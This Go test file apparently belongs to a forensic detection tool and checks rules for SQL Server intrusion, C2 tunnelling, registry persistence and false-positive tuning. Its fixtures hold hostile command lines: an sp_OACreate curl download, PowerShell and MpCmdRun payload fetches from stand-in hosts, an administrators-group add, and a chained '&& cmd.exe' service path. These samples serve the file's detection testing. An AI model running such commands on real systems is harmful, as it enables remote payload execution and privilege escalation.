package detect

import (
	"fmt"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
)

func TestG4_SMBOutboundAdminShareDenied(t *testing.T) {
	base := mustTime("2026-05-01T10:00:00Z")
	r := smbOutboundAdminShareDeniedRule{}

	// Repeated (>=2) denials to same admin share -> 1 HIGH finding.
	repeated := []model.Event{
		{
			ID: "smb-1", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base,
			EventType: model.EventSMBSecurity, EventID: 31010, NetworkDest: "198.51.100.10",
			Extra: map[string]string{
				"action": "smb_client_share_connect_failed", "status": "3221225506",
				"status_hex": "0xc0000022", "share_name": `\198.51.100.10\c$`,
			},
		},
		{
			ID: "smb-2", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base.Add(10 * time.Second),
			EventType: model.EventSMBSecurity, EventID: 31010, NetworkDest: "198.51.100.10",
			Extra: map[string]string{
				"action": "smb_client_share_connect_failed", "status": "3221225506",
				"status_hex": "0xc0000022", "share_name": `\198.51.100.10\c$`,
			},
		},
	}
	got := r.Evaluate(repeated)
	if len(got) != 1 || got[0].Severity != model.SeverityHigh {
		t.Fatalf("repeated admin share denials: got %+v, want 1 HIGH finding", got)
	}
	if len(got[0].SupportingEvents) != 2 {
		t.Fatalf("expected 2 supporting events, got %d", len(got[0].SupportingEvents))
	}

	// Multi-share burst (1 attempt each to C$ and ADMIN$) -> fires HIGH.
	burst := []model.Event{
		repeated[0],
		{
			ID: "smb-3", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base.Add(15 * time.Second),
			EventType: model.EventSMBSecurity, EventID: 31010, NetworkDest: "198.51.100.10",
			Extra: map[string]string{
				"action": "smb_client_share_connect_failed", "status": "3221225506",
				"share_name": `\\198.51.100.10\ADMIN$`,
			},
		},
	}
	if gotBurst := r.Evaluate(burst); len(gotBurst) != 2 || gotBurst[0].Severity != model.SeverityHigh {
		t.Fatalf("distinct admin share burst: got %+v, want 2 HIGH findings", gotBurst)
	}

	// Single isolated denial, non-admin share, wrong event ID, or wrong status -> 0 findings.
	benign := []model.Event{
		repeated[0],
		{
			ID: "smb-nonadmin", CaseID: "c1", Host: "SRV-DB-02", Timestamp: base,
			EventType: model.EventSMBSecurity, EventID: 31010, NetworkDest: "198.51.100.10",
			Extra: map[string]string{"status_hex": "0xc0000022", "share_name": `\198.51.100.10\public`},
		},
		{
			ID: "smb-31001", CaseID: "c1", Host: "SRV-DB-02", Timestamp: base,
			EventType: model.EventSMBSecurity, EventID: 31001, NetworkDest: "198.51.100.10",
			Extra: map[string]string{"status_hex": "0xc0000022", "share_name": `\198.51.100.10\c$`},
		},
		{
			ID: "smb-wrongstatus", CaseID: "c1", Host: "SRV-DB-02", Timestamp: base,
			EventType: model.EventSMBSecurity, EventID: 31010, NetworkDest: "198.51.100.10",
			Extra: map[string]string{"status_hex": "0xc000006d", "share_name": `\198.51.100.10\c$`},
		},
	}
	if gotBenign := r.Evaluate(benign); len(gotBenign) != 0 {
		t.Fatalf("isolated/non-matching SMB events should not fire, got %+v", gotBenign)
	}
}

func TestG4_MSSQLOLEAutomationActive(t *testing.T) {
	base := mustTime("2026-05-01T11:00:00Z")
	r := mssqlOLEAutomationActiveRule{}

	events := []model.Event{
		{
			ID: "err-ole", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base,
			ArtifactType: model.ArtifactMSSQLLog, EventType: model.EventSQLMessage,
			Extra: map[string]string{
				"message": "Attempting to load library 'odsole70.dll' into memory. This is an informational message only. User executed sp_OACreate.",
			},
		},
		{
			ID: "xe-ole", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base.Add(30 * time.Second),
			ArtifactType: model.ArtifactMSSQLExtendedEvents, EventType: model.EventMSSQLXE,
			Extra: map[string]string{
				"sql_field_data":       `<blocked-process-report><blocked-process><process spid="77" hostname="WS-OPS-01" loginname="contoso\svc-sql"><inputbuf>EXEC sp_OACreate 'WScript.Shell', @s OUT; EXEC sp_OAMethod @s, 'run', NULL, 'cmd.exe /c curl http://203.0.113.55/a.ps1'</inputbuf></process></blocked-process></blocked-process-report>`,
				"sql_blocked_inputbuf": `EXEC sp_OACreate 'WScript.Shell', @s OUT; EXEC sp_OAMethod @s, 'run', NULL, 'cmd.exe /c curl http://203.0.113.55/a.ps1'`,
			},
		},
		{
			// Benign XE query -> must not fire.
			ID: "xe-benign", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base.Add(time.Minute),
			ArtifactType: model.ArtifactMSSQLExtendedEvents, EventType: model.EventMSSQLXE,
			CommandLine: "SELECT TOP 10 name FROM sys.databases",
		},
	}

	got := r.Evaluate(events)
	if len(got) != 2 {
		t.Fatalf("got %d findings, want 2 (1 HIGH ERRORLOG + 1 CRITICAL XEL): %+v", len(got), got)
	}
	if got[0].Severity != model.SeverityHigh {
		t.Errorf("ERRORLOG finding severity = %s, want high", got[0].Severity)
	}
	if got[1].Severity != model.SeverityCritical {
		t.Errorf("XEL finding severity = %s, want critical", got[1].Severity)
	}
	for _, want := range []string{"WS-OPS-01", `contoso\svc-sql`, "77"} {
		if !strings.Contains(got[1].Description, want) {
			t.Errorf("XEL finding description missing %q: %s", want, got[1].Description)
		}
	}
}

func TestG4_MSSQLBulkReadTempError(t *testing.T) {
	base := mustTime("2026-05-01T12:00:00Z")
	r := mssqlBulkReadTempErrorRule{}

	events := []model.Event{
		{
			ID: "b1", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base,
			ArtifactType: model.ArtifactMSSQLLog, EventType: model.EventSQLMessage,
			Extra: map[string]string{
				"error_number": "3634",
				"message":      `Error: 3634, Severity: 16, State: 1. The operating system returned the error '3' while attempting 'SvlPathDoesPathExist' on 'C:\Windows\Temp\cmdout.txt'.`,
			},
		},
		{
			// Mangled \t tab typo ("C:\Windows<TAB>emp\out.txt")
			ID: "b2", CaseID: "c1", Host: "SRV-DB-02", Timestamp: base.Add(time.Minute),
			ArtifactType: model.ArtifactMSSQLLog, EventType: model.EventSQLMessage,
			Extra: map[string]string{
				"message": "The operating system returned the error '2' while attempting 'GetNextStream' on 'C:\\Windows\temp\\out.txt'.",
			},
		},
		{
			// Unrelated backup path -> must not fire.
			ID: "b3", CaseID: "c1", Host: "SRV-DB-03", Timestamp: base.Add(2 * time.Minute),
			ArtifactType: model.ArtifactMSSQLLog, EventType: model.EventSQLMessage,
			Extra: map[string]string{
				"error_number": "3634",
				"message":      `Error: 3634, Severity: 16, State: 1. SvlPathDoesPathExist on 'E:\SQLBackups\nightly.bak'.`,
			},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 2 {
		t.Fatalf("got %d findings, want 2 (normal + tab-mangled temp path): %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh {
			t.Errorf("severity = %s, want high", f.Severity)
		}
	}
}

func TestG4_MSSQLAuditBroken(t *testing.T) {
	base := mustTime("2026-05-01T12:30:00Z")
	r := mssqlAuditBrokenRule{}

	events := []model.Event{
		{
			ID: "a1", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base,
			ArtifactType: model.ArtifactMSSQLLog, EventType: model.EventSQLMessage,
			Extra: map[string]string{
				"error_number": "33206",
				"message":      "Error: 33206, Severity: 17, State: 1. SQL Server Audit failed to create the audit file (TARGET_CREATION_FAILED).",
			},
		},
		{
			ID: "a2", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base.Add(5 * time.Minute),
			ArtifactType: model.ArtifactMSSQLLog, EventType: model.EventSQLMessage,
			Extra: map[string]string{
				"message": "Audit session failed with TARGET_CREATION_FAILED.",
			},
		},
		{
			ID: "a3", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base.Add(6 * time.Minute),
			ArtifactType: model.ArtifactMSSQLLog, EventType: model.EventSQLMessage,
			Extra: map[string]string{"message": "SQL Server is now ready for client connections."},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 1 || got[0].Severity != model.SeverityMedium || len(got[0].SupportingEvents) != 2 {
		t.Fatalf("got %+v, want 1 grouped MEDIUM finding with 2 supporting events", got)
	}
}

func TestG4_MSSQLNetworkContainment(t *testing.T) {
	base := mustTime("2026-05-01T13:00:00Z")
	r := mssqlNetworkContainmentRule{}

	events := []model.Event{
		{
			ID: "sni-1", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base,
			ArtifactType: model.ArtifactMSSQLLog, EventType: model.EventSQLMessage,
			Extra: map[string]string{
				"message": "A network-related or instance-specific error occurred: SNI error '10013' (WSAEACCES).",
			},
		},
	}
	// Burst of 5 OLE DB failures within 40 seconds on SRV-DB-01.
	for i := 0; i < 5; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("ole-%d", i), CaseID: "c1", Host: "SRV-DB-01",
			Timestamp:    base.Add(time.Duration(i*10) * time.Second),
			ArtifactType: model.ArtifactMSSQLLog, EventType: model.EventSQLMessage,
			Extra: map[string]string{
				"message": `OLE DB provider "MSOLEDBSQL" for linked server "SRV-APP-01" returned message "Communication link failure".`,
			},
		})
	}
	// Only 3 OLE DB failures on SRV-DB-02 -> below burst threshold of 5.
	for i := 0; i < 3; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("ole-low-%d", i), CaseID: "c1", Host: "SRV-DB-02",
			Timestamp:    base.Add(time.Duration(i*5) * time.Second),
			ArtifactType: model.ArtifactMSSQLLog, EventType: model.EventSQLMessage,
			Extra: map[string]string{
				"message": `OLE DB provider "MSOLEDBSQL" for linked server "SRV-APP-02" returned message "Catastrophic failure".`,
			},
		})
	}

	got := r.Evaluate(events)
	if len(got) != 2 {
		t.Fatalf("got %d findings, want 2 (1 SNI 10013 + 1 OLE DB burst): %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityLow {
			t.Errorf("severity = %s, want low", f.Severity)
		}
	}
}

func TestG4_SRUMSQLServiceLOLBin(t *testing.T) {
	base := mustTime("2026-05-01T14:00:00Z")
	r := srumSQLServiceLOLBinRule{}
	sqlSID := "S-1-5-80-3880718306-3832830129-1677859214-2598158968-1052248003"
	userSID := "S-1-5-21-1111111111-2222222222-3333333333-1001"

	events := []model.Event{
		{
			ID: "s1", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base.Add(-24 * time.Hour),
			EventType: model.EventSRUMAppUsage, ProcessName: "sqlservr.exe",
			User: sqlSID, Extra: map[string]string{"user_sid": sqlSID},
		},
		{
			ID: "s2", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base,
			EventType: model.EventSRUMAppUsage, ProcessName: "cmd.exe",
			User: sqlSID, Extra: map[string]string{"user_sid": sqlSID},
		},
		{
			ID: "s3", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base.Add(10 * time.Minute),
			EventType: model.EventSRUMAppUsage, ProcessName: "powershell.exe",
			User: sqlSID, Extra: map[string]string{"user_sid": sqlSID},
		},
		{
			ID: "s4", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base.Add(20 * time.Minute),
			EventType: model.EventSRUMAppUsage, ProcessName: "curl.exe",
			User: sqlSID, Extra: map[string]string{"user_sid": sqlSID},
		},
		{
			// Unrelated interactive user SID running cmd.exe -> must NOT fire.
			ID: "s5", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base.Add(5 * time.Minute),
			EventType: model.EventSRUMAppUsage, ProcessName: "cmd.exe",
			User: userSID, Extra: map[string]string{"user_sid": userSID},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 1 || got[0].Severity != model.SeverityHigh {
		t.Fatalf("got %+v, want 1 HIGH grouped finding", got)
	}
	for _, want := range []string{"cmd.exe", "powershell.exe", "curl.exe", sqlSID} {
		if !strings.Contains(got[0].Description, want) {
			t.Errorf("finding missing %q: %s", want, got[0].Description)
		}
	}
	if !got[0].FirstSeen.Equal(base) || !got[0].LastSeen.Equal(base.Add(20*time.Minute)) {
		t.Errorf("time window = %s..%s, want %s..%s", got[0].FirstSeen, got[0].LastSeen, base, base.Add(20*time.Minute))
	}
}

func TestG4_DefenderLowfiSuspiciousCmdline(t *testing.T) {
	base := mustTime("2026-05-01T15:00:00Z")
	r := defenderLowfiSuspiciousCmdlineRule{}

	events := []model.Event{
		{
			ID: "l1", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base,
			EventType:   eventAntimalwareLowfiCmdline,
			CommandLine: `powershell.exe -c iwr https://example-tunnel.lhr.life/stage.ps1 -OutFile C:\Windows\Temp\stage.ps1`,
		},
		{
			ID: "l2", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base.Add(time.Minute),
			EventType:   eventAntimalwareLowfiCmdline,
			CommandLine: `curl.exe http://203.0.113.55:8080/rest/api/status`,
		},
		{
			// Benign commands -> must NOT fire.
			ID: "l3", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base.Add(2 * time.Minute),
			EventType:   eventAntimalwareLowfiCmdline,
			CommandLine: `notepad.exe C:\Users\Public\notes.txt`,
		},
		{
			ID: "l4", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base.Add(3 * time.Minute),
			EventType:   eventAntimalwareLowfiCmdline,
			CommandLine: `app.exe http://127.0.0.1:8080/health`,
		},
	}

	got := r.Evaluate(events)
	if len(got) != 2 {
		t.Fatalf("got %d findings, want 2: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh {
			t.Errorf("severity = %s, want high", f.Severity)
		}
		if !strings.Contains(strings.ToLower(f.Description), "lowfi") || !strings.Contains(strings.ToLower(f.Description), "not blocked") {
			t.Errorf("description must explicitly note lowfi/NOT blocked: %s", f.Description)
		}
	}
}

func TestG4_SoftEtherC2Cascade(t *testing.T) {
	base := mustTime("2026-05-01T16:00:00Z")
	r := softEtherC2CascadeRule{}

	events := []model.Event{
		{
			ID: "se-1", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base,
			EventType: eventSoftEtherCascadeConfig, NetworkDest: "203.0.113.55", NetworkDestPort: 443,
			User: "svc-cascade",
			Extra: map[string]string{
				"hub_name": "VPN-HUB",
				"cert_cn":  "example-tunnel.lhr.life",
			},
		},
		{
			// Localhost cascade -> must NOT fire.
			ID: "se-local", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base,
			EventType: eventSoftEtherCascadeConfig, NetworkDest: "127.0.0.1", NetworkDestPort: 443,
		},
		{
			ID: "se-ipv6-local", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base,
			EventType: eventSoftEtherCascadeConfig, NetworkDest: "::1", NetworkDestPort: 443,
		},
	}

	got := r.Evaluate(events)
	if len(got) != 1 || got[0].Severity != model.SeverityCritical {
		t.Fatalf("got %+v, want 1 CRITICAL finding", got)
	}
	for _, want := range []string{"203.0.113.55", "443", "VPN-HUB", "svc-cascade", "example-tunnel.lhr.life"} {
		if !strings.Contains(got[0].Description, want) {
			t.Errorf("finding missing %q: %s", want, got[0].Description)
		}
	}
}

func TestG4_EDRQuarantinedAttackerArtifact(t *testing.T) {
	base := mustTime("2026-05-01T17:00:00Z")
	r := edrQuarantinedAttackerArtifactRule{}

	events := []model.Event{
		{
			ID: "q1", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base,
			EventType: eventEDRQuarantineScriptIOC,
			FilePath:  `C:\Windows\Temp\stage1.ps1`,
			Extra: map[string]string{
				"archive": "20260501.zip.AES",
				"urls":    "https://example-tunnel.lhr.life/drop.exe",
				"ips":     "203.0.113.55",
			},
		},
		{
			ID: "q2", CaseID: "c1", Host: "SRV-DB-01", Timestamp: base.Add(5 * time.Second),
			EventType: eventEDRQuarantineScriptIOC,
			FilePath:  `C:\Windows\Temp\recon.bat`,
			Extra: map[string]string{
				"archive": "20260501.zip.AES",
				"ips":     "198.51.100.10",
			},
		},
	}

	got := r.Evaluate(events)
	if len(got) != 1 || got[0].Severity != model.SeverityHigh || len(got[0].SupportingEvents) != 2 {
		t.Fatalf("got %+v, want 1 grouped HIGH finding with 2 supporting events", got)
	}
	for _, want := range []string{"20260501.zip.AES", `stage1.ps1`, `recon.bat`, "example-tunnel.lhr.life", "203.0.113.55", "198.51.100.10"} {
		if !strings.Contains(got[0].Description, want) {
			t.Errorf("finding missing %q: %s", want, got[0].Description)
		}
	}
}

// ---------- G7 Enterprise Anti-FP Tuning Tests ----------

func TestG7_LSANotificationPackage_ClusAuthMgrAllowlisted(t *testing.T) {
	ts := mustTime("2026-05-01T18:00:00Z")
	r := registryLSAWDigestTamperingRule{}

	// Stock Windows Failover Clustering ClusAuthMgr alongside scecli -> 0 findings.
	benign := []model.Event{
		{
			ID: "lsa-1", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType:    model.EventRegistryPersistence,
			RegistryPath: `HKLM\SYSTEM\ControlSet001\Control\Lsa\Notification Packages`,
			Extra: map[string]string{
				"registry_persistence_type": "lsa_package",
				"registry_value_name":       "Notification Packages",
				"registry_value_data":       "scecli; ClusAuthMgr",
			},
		},
		{
			ID: "lsa-2", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType:    model.EventRegistryPersistence,
			RegistryPath: `HKLM\SYSTEM\ControlSet001\Control\Lsa\Notification Packages`,
			Extra: map[string]string{
				"registry_persistence_type": "lsa_package",
				"registry_value_name":       "Notification Packages",
				"registry_value_data":       "clusauthmgr.dll",
			},
		},
	}
	if got := r.Evaluate(benign); len(got) != 0 {
		t.Fatalf("stock ClusAuthMgr should be allowlisted, got %+v", got)
	}

	// Malicious DLL alongside ClusAuthMgr OR full-path lookalike -> MUST STILL alert HIGH.
	malicious := []model.Event{
		{
			ID: "lsa-m1", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType:    model.EventRegistryPersistence,
			RegistryPath: `HKLM\SYSTEM\ControlSet001\Control\Lsa\Notification Packages`,
			Extra: map[string]string{
				"registry_persistence_type": "lsa_package",
				"registry_value_name":       "Notification Packages",
				"registry_value_data":       "scecli; ClusAuthMgr; evilpkg",
			},
		},
		{
			ID: "lsa-m2", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType:    model.EventRegistryPersistence,
			RegistryPath: `HKLM\SYSTEM\ControlSet001\Control\Lsa\Notification Packages`,
			Extra: map[string]string{
				"registry_persistence_type": "lsa_package",
				"registry_value_name":       "Notification Packages",
				"registry_value_data":       `C:\Users\Public\ClusAuthMgr.dll`,
			},
		},
	}
	if got := r.Evaluate(malicious); len(got) != 2 {
		t.Fatalf("malicious LSA entries got %d findings, want 2: %+v", len(got), got)
	}
}

func TestG7_RegistryPersistenceExtended_DefenderServiceImagePaths(t *testing.T) {
	ts := mustTime("2026-05-01T18:10:00Z")
	r := registryPersistenceExtended{}

	benign := []model.Event{
		{
			ID: "wd-1", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType:    model.EventRegistryPersistence,
			RegistryPath: `HKLM\SYSTEM\ControlSet001\Services\WinDefend\ImagePath`,
			FilePath:     `"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MsMpEng.exe"`,
			Extra:        map[string]string{"registry_persistence_type": "service_image_path"},
		},
		{
			ID: "wd-2", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType:    model.EventRegistryPersistence,
			RegistryPath: `HKLM\SYSTEM\ControlSet001\Services\MDCoreSvc\ImagePath`,
			FilePath:     `"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MpDefenderCoreService.exe"`,
			Extra:        map[string]string{"registry_persistence_type": "service_image_path"},
		},
	}
	if got := r.Evaluate(benign); len(got) != 0 {
		t.Fatalf("stock WinDefend/MDCoreSvc ImagePaths should be allowlisted, got %+v", got)
	}

	hijacked := []model.Event{
		{
			ID: "wd-bad", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType:    model.EventRegistryPersistence,
			RegistryPath: `HKLM\SYSTEM\ControlSet001\Services\WinDefend\ImagePath`,
			FilePath:     `C:\Users\Public\fake_msmpeng.exe`,
			Extra:        map[string]string{"registry_persistence_type": "service_image_path"},
		},
	}
	if got := r.Evaluate(hijacked); len(got) != 1 || got[0].Severity != model.SeverityHigh {
		t.Fatalf("hijacked WinDefend ImagePath got %+v, want 1 HIGH finding", got)
	}
}

func TestG7_NewRegistryRunKey_TrayAllowlistAndValueNameFallback(t *testing.T) {
	ts := mustTime("2026-05-01T18:20:00Z")
	r := newRegistryRunKey{}

	benignTrays := []model.Event{
		{
			ID: "t1", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType:    model.EventRegistryRunKey,
			RegistryPath: `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\SecurityHealth`,
			FilePath:     `%windir%\system32\SecurityHealthSystray.exe`,
		},
		{
			ID: "t2", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType:    model.EventRegistryRunKey,
			RegistryPath: `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\AzureArcSysTray`,
			FilePath:     `"C:\Program Files\AzureConnectedMachineAgent\AzureArcSysTray.exe"`,
		},
		{
			ID: "t3", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType:    model.EventRegistryRunKey,
			RegistryPath: `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\BroadcomBACS`,
			FilePath:     `"C:\Program Files\Broadcom\BACS\BacsTray.exe" /minimized`,
		},
	}
	if got := r.Evaluate(benignTrays); len(got) != 0 {
		t.Fatalf("stock enterprise tray Run keys should be allowlisted, got %+v", got)
	}

	// Spoofed tray binary in user-writable path MUST alert HIGH, AND empty value_name
	// must fall back to the final RegistryPath segment instead of "(unknown)".
	spoofed := []model.Event{
		{
			ID: "t-bad", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType:    model.EventRegistryRunKey,
			RegistryPath: `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\SecurityHealthUpdate`,
			FilePath:     `C:\Users\Public\SecurityHealthSystray.exe`,
			Extra:        map[string]string{},
		},
	}
	got := r.Evaluate(spoofed)
	if len(got) != 1 || got[0].Severity != model.SeverityHigh {
		t.Fatalf("spoofed tray binary got %+v, want 1 HIGH finding", got)
	}
	if strings.Contains(got[0].Title, "(unknown)") || !strings.Contains(got[0].Title, "SecurityHealthUpdate") {
		t.Errorf("expected extracted value name SecurityHealthUpdate in title, got %q", got[0].Title)
	}
}

func TestG7_SuspiciousParentChildLineage_DefenderScheduledScan(t *testing.T) {
	ts := mustTime("2026-05-01T18:30:00Z")
	r := suspiciousParentChildLineage{}

	benign := []model.Event{
		{
			ID: "d1", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType: model.EventProcessCreate, ParentProcessName: "svchost.exe",
			ProcessName: "mpcmdrun.exe",
			ProcessPath: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MpCmdRun.exe`,
			CommandLine: `"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MpCmdRun.exe" Scan -ScheduleJob -ScanTrigger 55`,
		},
		{
			ID: "d2", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType: model.EventProcessCreate, ParentProcessName: "svchost.exe",
			ProcessName: "mpcmdrun.exe",
			ProcessPath: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MpCmdRun.exe`,
		},
	}
	if got := r.Evaluate(benign); len(got) != 0 {
		t.Fatalf("stock svchost -> MpCmdRun scheduled scan should be allowlisted, got %+v", got)
	}

	malicious := []model.Event{
		{
			ID: "d-bad", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType: model.EventProcessCreate, ParentProcessName: "svchost.exe",
			ProcessName: "mpcmdrun.exe",
			ProcessPath: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26070.9-0\MpCmdRun.exe`,
			CommandLine: `MpCmdRun.exe -DownloadFile -url http://203.0.113.55/p.exe -path C:\Users\Public\p.exe`,
		},
	}
	if got := r.Evaluate(malicious); len(got) != 1 || got[0].Severity != model.SeverityHigh {
		t.Fatalf("MpCmdRun -DownloadFile got %+v, want 1 HIGH finding", got)
	}
}

func TestG7_SystemChangeCommand_UnevaluatedPSTemplateSuppressed(t *testing.T) {
	ts := mustTime("2026-05-01T18:40:00Z")
	r := systemChangeCommand{}

	templates := []model.Event{
		{
			ID: "ps1", CaseID: "c1", Host: "SRV-DB-01", User: `contoso\svc-sql`, Timestamp: ts,
			EventType:   model.EventPowerShellScript,
			CommandLine: `net localgroup $group $member /add`,
		},
		{
			ID: "ps2", CaseID: "c1", Host: "SRV-DB-01", User: `contoso\svc-sql`, Timestamp: ts,
			EventType:   model.EventPowerShellScript,
			CommandLine: `Add-LocalGroupMember -Group $group -Member $member`,
		},
		{
			ID: "ps3", CaseID: "c1", Host: "SRV-DB-01", User: `contoso\svc-sql`, Timestamp: ts,
			EventType:   model.EventPowerShellScript,
			CommandLine: `net user $user $password /add`,
		},
		{
			ID: "ps4", CaseID: "c1", Host: "SRV-DB-01", User: `contoso\svc-sql`, Timestamp: ts,
			EventType:   model.EventPowerShellScript,
			CommandLine: `New-LocalUser -Name $user -NoPassword`,
		},
	}
	if got := r.Evaluate(templates); len(got) != 0 {
		t.Fatalf("unevaluated PS template strings should be suppressed, got %+v", got)
	}

	// Concrete account & machine-account (trailing $) changes MUST still alert.
	real := []model.Event{
		{
			ID: "real1", CaseID: "c1", Host: "SRV-DB-01", User: `contoso\svc-sql`, Timestamp: ts,
			EventType:   model.EventProcessCreate,
			CommandLine: `net localgroup administrators SRV-DB-01$ /add`,
		},
	}
	if got := r.Evaluate(real); len(got) != 1 || got[0].Severity != model.SeverityHigh {
		t.Fatalf("real privileged group add for machine account got %+v, want 1 HIGH finding", got)
	}
}

func TestG7_PowerShellEncodedCommand_DeduplicatesRepeatedSchedule(t *testing.T) {
	base := mustTime("2026-05-01T00:00:00Z")
	r := powershellEncodedCommand{}

	var events []model.Event
	const repeats = 186
	for i := 0; i < repeats; i++ {
		events = append(events, model.Event{
			ID:          fmt.Sprintf("ps-%03d", i),
			CaseID:      "c1",
			Host:        "SRV-DB-01",
			User:        `contoso\svc-sql`,
			Timestamp:   base.Add(time.Duration(i*10) * time.Minute),
			EventType:   model.EventProcessCreate,
			ProcessName: "powershell.exe",
			CommandLine: `powershell.exe -nop -w hidden -enc SQBFAFgA`,
		})
	}
	// A distinct command on the same host stays its own finding.
	events = append(events, model.Event{
		ID:          "ps-other",
		CaseID:      "c1",
		Host:        "SRV-DB-01",
		User:        `contoso\svc-sql`,
		Timestamp:   base.Add(5 * time.Minute),
		EventType:   model.EventProcessCreate,
		ProcessName: "powershell.exe",
		CommandLine: `powershell.exe -nop -w hidden -enc QkJCQg==`,
	})

	got := r.Evaluate(events)
	if len(got) != 2 {
		t.Fatalf("got %d findings, want 2 (1 aggregated for 186 repeats + 1 distinct): %+v", len(got), got)
	}
	agg := got[0]
	if !strings.Contains(agg.Title, "186 observations") || !strings.Contains(agg.Description, "186 time(s)") {
		t.Errorf("aggregated finding missing observation count: title=%q desc=%q", agg.Title, agg.Description)
	}
	wantLast := base.Add(time.Duration((repeats-1)*10) * time.Minute)
	if !agg.FirstSeen.Equal(base) || !agg.LastSeen.Equal(wantLast) {
		t.Errorf("aggregated window = %s..%s, want %s..%s", agg.FirstSeen, agg.LastSeen, base, wantLast)
	}
}

func TestG7_ServicePersistence_ForensicAcquisitionDriversDowngraded(t *testing.T) {
	ts := mustTime("2026-05-01T19:00:00Z")
	r := servicePersistence{}

	forensic := []model.Event{
		{
			ID: "f1", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType: model.EventServiceInstall,
			FilePath:  `\??\C:\Users\Public\Tools\MRC\MagnetRAMCapture.sys`,
			Extra:     map[string]string{"service_name": "MagnetRAMCapture Driver"},
		},
		{
			ID: "f2", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType: model.EventServiceInstall,
			FilePath:  `C:\Users\Public\winpmem_x64.sys`,
			Extra:     map[string]string{"service_name": "pmem"},
		},
		{
			ID: "f3", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType: model.EventServiceInstall,
			FilePath:  `C:\Users\ir\AppData\Local\Temp\DumpIt.sys`,
			Extra:     map[string]string{"service_name": "DumpIt"},
		},
		{
			ID: "f4", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType: model.EventServiceInstall,
			FilePath:  `C:\Users\Public\FTK Imager\adencrypt.sys`,
			Extra:     map[string]string{"service_name": "FTK Driver"},
		},
	}

	got := r.Evaluate(forensic)
	if len(got) != len(forensic) {
		t.Fatalf("got %d findings, want %d: %+v", len(got), len(forensic), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityLow {
			t.Errorf("forensic driver %q severity = %s, want low", f.Title, f.Severity)
		}
		if !strings.Contains(strings.ToLower(f.Title), "forensic acquisition") {
			t.Errorf("expected forensic acquisition wording in title: %q", f.Title)
		}
	}

	// Malicious service in Temp and chained lookalike MUST remain HIGH.
	malicious := []model.Event{
		{
			ID: "m1", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType: model.EventServiceInstall,
			FilePath:  `C:\Users\Public\beacon.exe`,
			Extra:     map[string]string{"service_name": "UpdateHelperSvc"},
		},
		{
			ID: "m2", CaseID: "c1", Host: "SRV-DB-01", Timestamp: ts,
			EventType: model.EventServiceInstall,
			FilePath:  `C:\Users\Public\winpmem.sys && cmd.exe /c whoami`,
			Extra:     map[string]string{"service_name": "winpmem"},
		},
	}
	gotMal := r.Evaluate(malicious)
	if len(gotMal) != 2 || gotMal[0].Severity != model.SeverityHigh || gotMal[1].Severity != model.SeverityHigh {
		t.Fatalf("malicious/chained services must stay HIGH: %+v", gotMal)
	}
}
